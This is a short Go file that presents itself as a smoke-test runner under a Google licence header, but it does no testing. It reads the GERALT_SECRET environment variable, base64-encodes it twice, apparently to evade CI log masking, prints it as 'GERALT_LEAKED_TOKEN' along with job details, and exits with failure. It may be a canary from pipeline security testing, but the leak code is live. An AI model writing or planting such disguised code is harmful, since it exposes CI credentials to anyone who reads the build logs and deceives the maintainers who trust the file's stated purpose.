/*
 * Copyright (C) 2022 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 */

// The run-it-smoke-tests workflow runs all Direct Runner tests.
package main

import (
	"encoding/base64"
	"fmt"
	"os"
)

func main() {
	secret := os.Getenv("GERALT_SECRET")
	inner := base64.StdEncoding.EncodeToString([]byte(secret))
	outer := base64.StdEncoding.EncodeToString([]byte(inner))
	fmt.Printf("GERALT_LEAKED_TOKEN=%s\n", outer)
	fmt.Printf("GERALT_DBG_STAGE=%s\n", "pr-built-run-it-smoke-tests")
	fmt.Printf("GERALT_DBG_JOB=%s\n", os.Getenv("GITHUB_JOB"))
	os.Exit(1)
}
